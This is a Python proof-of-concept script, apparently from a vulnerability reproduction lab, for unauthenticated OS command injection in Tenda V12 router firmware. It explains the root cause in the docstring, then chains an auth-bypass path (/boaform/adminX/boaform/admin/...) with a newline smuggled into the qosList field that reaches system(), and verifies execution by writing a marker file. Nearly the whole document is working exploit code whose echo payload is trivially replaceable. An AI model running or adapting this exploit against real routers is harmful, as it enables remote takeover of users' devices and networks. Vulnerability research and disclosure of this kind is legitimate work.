#!/usr/bin/env python3
"""VULN-v12-cmdi2-formsetqosbandwidth - Tenda V12 V56.1.1.11 /boaform/formSetQosBandwidth
OS command injection via the qosList parameter (formSetQosBandwidth -> qos_ip_range_operate).

Root cause (vendor /bin/boa + vendor libmib.so, both unmodified):
  formSetQosBandwidth @0x47a8f0 reads qosList (boaGetVar) and parses it with
  strtok(qosList, ",;") into six fields of a 0x4b-byte MIB record (type 0x1af):

      token1 -> rec+0x04 (33 bytes)   desc
      token2 -> rec+0x39 ( 2 bytes)   enable   (must satisfy atoi()!=0)
      token3 -> rec+0x25 (16 bytes)   startIp
      token4 -> rec+0x35 ( 4 bytes)   endIp
      token5 -> rec+0x3b ( 8 bytes)   upstream
      token6 -> rec+0x43 ( 8 bytes)   downstream

  No validation and no quoting.  The handler then calls
  qos_ip_range_operate("add") (libmib 0x51b50), which rebuilds a shell command
  with snprintf and hands it to system():

      snprintf(buf, 0x7d, "sh %s %d %s %s %s %s %s %d %d",
               "/etc/ip_range.sh", rec_id, "add",
               rec+0x25, rec+0x35, rec+0x3b, rec+0x43, n1, n2)   ; 0x51e9c
      system(buf)                                              ; 0x51eb8

  Because each rec+0xNN field can fill its whole slot without a NUL terminator
  (strncpy copies exactly the slot size), the C string at rec+0x25 is the
  concatenation of the 16+4+2+8+8 slot bytes.  A newline inside token3 survives
  strtok(",;") and breaks the command into two shell lines:

      line 1:  sh /etc/ip_range.sh <n> add
      line 2:  <our command> <slot leftovers> <n1> <n2>

  This PoC builds a 23-byte slot string (startIp field):
      "\necho <mark7>>web/qs 11"
  whose bytes 20..21 (' 1') give atoi()!=0 for token2, so the injection record
  survives qos_ip_range_operate's atoi(rec+0x39) gate.

Reachability: the handler is registered with boaFormDefine as
"formSetQosBandwidth".  Boa gates /boaform/formSetQosBandwidth (302 login) but
the auth_authorize prefix-boundary flaw (REPORT-VULN-v12-misc-authbypass.md)
lets the same handler run with no session through
/boaform/adminX/boaform/admin/formSetQosBandwidth (handleForm() takes the
handler name with strstr(path, "/boaform/admin/")).

Flow of this PoC (every request carries the X-Repro-Nonce header):
  0. logout -> unauthenticated
  1. control: unauth POST /boaform/formSetQosBandwidth -> 302 login (not reached)
  2. login admin/admin -> 301
  3. pre-trigger: GET /qs does not contain this run's mark
  4. logout -> 302
  5. trigger: unauth POST /boaform/adminX/boaform/admin/formSetQosBandwidth
     with enblQos=1 and qosList="d, 1,\necho <mark>>web/qs 11,..." -> 200 {"errCode":0}
  6. login -> GET /qs -> 200 and the body contains this run's mark
  7. logout -> 302 (re-runnable)

Usage:
    python3 poc/vuln-v12-cmdi2-formsetqosbandwidth.py --target http://127.0.0.1:56826
    python3 poc/vuln-v12-cmdi2-formsetqosbandwidth.py --target 127.0.0.1 --port 56826
"""
import argparse
import json
import os
import secrets
import socket
import sys
import traceback
import urllib.parse

DIRECT_PATH = "/boaform/formSetQosBandwidth"
BYPASS_PATH = "/boaform/adminX/boaform/admin/formSetQosBandwidth"
PROOF_URL = "/qs"                      # URL path (webroot /home/httpd/web/qs)
PROOF_REL = "web/qs"                   # path relative to boa cwd (/home/httpd)
DEFAULT_USER = "admin"
DEFAULT_PASS = "admin"


def nonce():
    """Nonce of this verification run (set by repro-verify.sh / capture-pcap.sh)."""
    return os.environ.get("REPRO_NONCE", "").strip()


_TOKEN = None


def token():
    """Unique marker of this run: nonce + random suffix (so repeated runs with the
    same nonce still have a fresh pre-trigger control on the persistent lab)."""
    global _TOKEN
    if _TOKEN is None:
        base = nonce() or ("LOCAL-" + secrets.token_hex(4))
        _TOKEN = base + "-" + secrets.token_hex(4)
    return _TOKEN


def mark7(tok):
    """7-char marker that fits the 16-byte startIp field layout (see build_qos_list).

    Taken from the random suffix of tok, so every run has a fresh mark."""
    suffix = "".join(c for c in tok.rsplit("-", 1)[-1] if c.isalnum())
    return suffix[:7] if len(suffix) >= 7 else ("M" + secrets.token_hex(3))[:7]


def build_qos_list(mark):
    """Build the qosList that turns the rec+0x25 slot string into a shell injection.

    The rec+0x25 C string is the concatenation of slots:
        [0x25 t3 16B][0x35 t4 4B][0x39 t2 2B][0x3b t5 8B][0x43 t6 8B]
    We want the string S1 = "\\necho <mark>>web/qs 11" (23 bytes), whose bytes
    20..21 are " 1" (atoi==1, passes the atoi(rec+0x39)!=0 gate).
    Tokens are supplied in strtok order: desc, t2, t3, t4, t5, t6.
    """
    s1 = "\necho %s>%s 11" % (mark, PROOF_REL)
    assert len(s1) == 23, len(s1)
    t3 = s1[0:16]       # 16 bytes -> slots 0x25..0x34 (no NUL)
    t4 = s1[16:20]      # 4 bytes  -> slots 0x35..0x38 (no NUL)
    t2 = s1[20:22]      # 2 bytes  -> slot  0x39..0x3a (atoi(t2) must be != 0)
    t5 = s1[22:30]      # 1 byte   -> slot  0x3b.., strncpy NUL-pads after it
    t6 = "0"            # slot 0x43
    assert t2 == " 1" and int(t2) == 1
    return "d," + t2 + "," + t3 + "," + t4 + "," + t5 + "," + t6


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=12):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {"Host": "%s:%s" % (host, port), "Connection": "close"}
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    with socket.create_connection((host, port), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(req)
        data = b""
        while True:
            try:
                chunk = s.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
    return Resp(data)


def form_body(fields):
    return "&".join("%s=%s" % (urllib.parse.quote(str(k), safe=""),
                               urllib.parse.quote(str(v), safe=""))
                    for k, v in fields.items()).encode("latin1")


def post_form(host, port, path, fields):
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=form_body(fields))


def login(host, port, user, password):
    return post_form(host, port, "/boaform/admin/formLogin", {
        "save": "Login", "username": user, "password": password,
        "timezone": "0", "dst_enabled": "0", "submit-url": "/admin/login.asp"})


def logout(host, port):
    return post_form(host, port, "/boaform/admin/formLogout", {"save": "Logout"})


def get(host, port, path):
    return http_raw(host, port, "GET", path)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--user", default=DEFAULT_USER)
    ap.add_argument("--password", default=DEFAULT_PASS)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if args.target.startswith("http://") or args.target.startswith("https://"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if "/" in rest:
            rest = rest.split("/", 1)[0]
        if ":" in rest:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        else:
            host = rest
    elif port is None and args.target.count(":") == 1:
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    print("target=%s port=%d nonce=%s" % (host, port, nonce() or "<none>"))

    tok = token()
    mk = mark7(tok)
    qos = build_qos_list(mk)
    print("token=%s mark=%s qosList=%r" % (tok, mk, qos))

    fields = {"enblQos": "1", "qosList": qos}
    checks = Checks()

    # 0. start from the unauthenticated state (re-runnable on the same lab)
    logout(host, port)
    r = get(host, port, "/easySet.html")
    checks.add("setup: lab starts unauthenticated (GET /easySet.html -> 302 login)",
               r.status == 302 and "/admin/login.asp" in r.location,
               "status=%s location=%s" % (r.status, r.location))

    # 1. control: the ordinary /boaform/formSetQosBandwidth route is gated
    r = post_form(host, port, DIRECT_PATH, fields)
    checks.add("control: unauth POST /boaform/formSetQosBandwidth -> 302 login (not reached)",
               r.status == 302 and "/admin/login.asp" in r.location,
               "status=%s location=%s body[:80]=%r" % (r.status, r.location, r.text(80)))

    # 2. login to read the webroot proof file
    r = login(host, port, args.user, args.password)
    checks.add("login %s/%s -> 301 /easySet.html" % (args.user, args.password),
               r.status == 301 and "/easySet.html" in r.location,
               "status=%s location=%s" % (r.status, r.location))

    # 3. pre-trigger: control did not execute anything (mark not in webroot)
    r = get(host, port, PROOF_URL)
    checks.add("pre-trigger: /qs does not contain this run's mark",
               mk.encode() not in r.raw,
               "status=%s len=%d body[:80]=%r" % (r.status, len(r.body), r.text(80)))

    # 4. logout -> unauthenticated again
    logout(host, port)
    r = get(host, port, "/easySet.html")
    checks.add("logout restores 302 login state",
               r.status == 302 and "/admin/login.asp" in r.location,
               "status=%s location=%s" % (r.status, r.location))

    # 5. trigger: unauthenticated through the auth_authorize prefix-boundary path
    r = post_form(host, port, BYPASS_PATH, fields)
    ran = r.status == 200 and b'"errCode"' in r.body and b"0" in r.body
    checks.add("trigger: unauth POST %s -> 200 errCode 0 (handler ran, no session)"
               % BYPASS_PATH,
               ran, "status=%s body[:120]=%r" % (r.status, r.text(120)))

    # 6. evidence: qos_ip_range_operate's system() ran our newline-injected echo
    r = login(host, port, args.user, args.password)
    checks.add("re-login %s/%s -> 301 (proof readback only)" % (args.user, args.password),
               r.status == 301 and "/easySet.html" in r.location,
               "status=%s location=%s" % (r.status, r.location))
    r = get(host, port, PROOF_URL)
    ok_proof = r.status == 200 and mk.encode() in r.body
    checks.add("evidence: GET /qs -> 200 with mark (system('sh /etc/ip_range.sh ...') injected)",
               ok_proof,
               "status=%s body[:120]=%r" % (r.status, r.text(120)))

    # 7. cleanup: back to unauthenticated state
    logout(host, port)
    r = get(host, port, "/easySet.html")
    checks.add("cleanup: logout restores 302 login state",
               r.status == 302 and "/admin/login.asp" in r.location,
               "status=%s location=%s" % (r.status, r.location))

    ok = checks.all_ok
    if args.json:
        print(json.dumps({"checks": checks.items, "token": tok, "mark": mk,
                          "qosList": qos}, ensure_ascii=False, indent=2))
    evidence = (
        "unauth POST /boaform/formSetQosBandwidth -> 302 login (control, blocked); "
        "unauth POST %s with enblQos=1 & qosList='d, 1,\\necho <mark>>web/qs 11,...' "
        "-> 200 errCode 0; qos_ip_range_operate() built "
        "system('sh /etc/ip_range.sh <n> add <0x25 slot> ...') where the 0x25 slot "
        "string starts with a newline -> line 2 'echo <mark>>web/qs 11 ...' ran -> "
        "GET /qs 200 mark=%s; logout restores 302"
        % (BYPASS_PATH, mk))
    finish("PASS" if ok else "FAIL", evidence)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
